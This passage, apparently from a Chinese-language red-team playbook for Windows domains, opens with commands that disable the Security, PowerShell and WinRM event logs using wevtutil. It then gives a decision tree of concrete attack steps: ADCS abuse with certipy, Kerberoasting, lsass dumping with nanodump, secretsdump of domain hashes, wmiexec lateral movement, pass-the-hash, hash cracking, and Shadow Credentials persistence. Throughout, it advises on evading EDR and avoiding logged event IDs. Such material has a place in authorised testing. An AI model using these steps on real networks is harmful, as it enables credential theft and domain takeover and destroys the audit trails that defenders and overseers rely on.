⑦ 命令混淆：不用 cmd.exe /c，改 Win32 API 直接 CreateProcess；参数用环境变量拼接、避免明文字符串
⑧ 日志侧：wevtutil sl <log> /e:false 关单一日志（极响，仅应急）；正常做法是 patch ETW + 控制产生量
```

```powershell
# 关单一日志（示例，事后必须恢复）
wevtutil sl "Microsoft-Windows-PowerShell/Operational" /e:false
wevtutil sl "Microsoft-Windows-WinRM/Operational" /e:false
wevtutil sl "Security" /e:false
# 恢复
wevtutil sl "Security" /e:true
```

---

## 七、选型决策树

1. **只有普通域用户，想最快拿到第一个高权身份** → 先 `certipy find -vulnerable`（ADCS 的 ESC1/ESC6/ESC8 命中率最高，一条命令从域用户到域管）；ADCS 干净则走 `GetUserSPNs.py -request`（Kerberoast）+ `GetNPUsers.py`（AS-REP），离线爆破不触发锁定。
2. **已有目标主机本地管理员，要捞本机所有身份** → 顺序固定：`lsass dump`（1.1 或 1.4，拿交互式登录的域管）→ `reg save` 三 hive（1.6，拿本地账户 + LSA secrets + 缓存域凭据）→ DPAPI/浏览器/客户端（1.7–1.10，拿业务系统口令，往往是横向到非 Windows 资产的唯一路径）→ PS 历史 + 配置（1.11，成本最低、常被漏）。
3. **目标开了 RunAsPPL / EDR 拦 dump** → 不上 procdump；直接 `nanodump --ssp`（内存产出、不落盘）或先解 PPL（易受攻击驱动）再 `--fork --write`；同时准备 Plan B：`reg save` + DPAPI 离线，绕开 lsass 完全不打。
4. **拿到域管 / 复制权限** → 直接 `secretsdump -just-dc-ntlm`（2.1）而不是去 DC 上抠 NTDS.dit（2.2 噪音大、动 VSS）；只要 krbtgt 就 `-just-dc-user krbtgt`，事件量最小。
5. **要横向但不许留服务（EDR 盯 7045）** → `wmiexec`（3.2）或 `atexec`（3.4）；`psexec`/`smbexec` 只在需要 SYSTEM 交互 shell 且能接受 7045 时用；WinRM（3.5）适合要 PowerShell 语义但要接受 4104。
6. **只有 hash 没有明文** → 先 `Rubeus asktgt /opsec` 换 Kerberos 票据（服务端看到的是 4768 而非 4776，更接近正常流量），再 `-k -no-pass` 打全链；PtH 只在目标不支持 Kerberos 或需要 NTLM 的场景用。
7. **要打 Linux 侧** → 优先配置文件（4.3）和 `authorized_keys`（4.1），这两条零工具、零告警；内存抓取（4.2）只在能确认 `ptrace_scope=0` 且 auditd 无 ptrace 规则时做。
8. **拿到一堆 hash 要决定投多少算力** → 先看域密码策略（`--pass-pol`）：最小长度 ≤8 且无复杂度 → `best64.rule` 十分钟见效；≥12 位带复杂度 → 放弃纯字典，改用「公司名+年份+符号」定制规则（5.3），并优先打 Kerberoast 的 RC4 票据（13100 比 AES 快 4–10 倍）。
9. **要长期驻留而非一次性拿权** → 不做计划任务/服务（4698/7045 必留），走 Shadow Credentials（2.9，5136 一条，且能随时续证）或 ADCS 证书（20，4887 一条，10 年有效）；两者都必须记录 DeviceID/SerialNumber 以便收尾清理。
10. **必须评估暴露面再决定动作** → 先确认监控能力：`Get-WinEvent -ListLog *` 看 Sysmon 是否存在、`wevtutil gl Security` 看审计策略、`Get-MpComputerStatus` 看 Defender 状态；Sysmon + 4104 全开的环境只走 1.4 + 2.1 + 3.2 这三条最短路径，其余手法留给低监控网段。
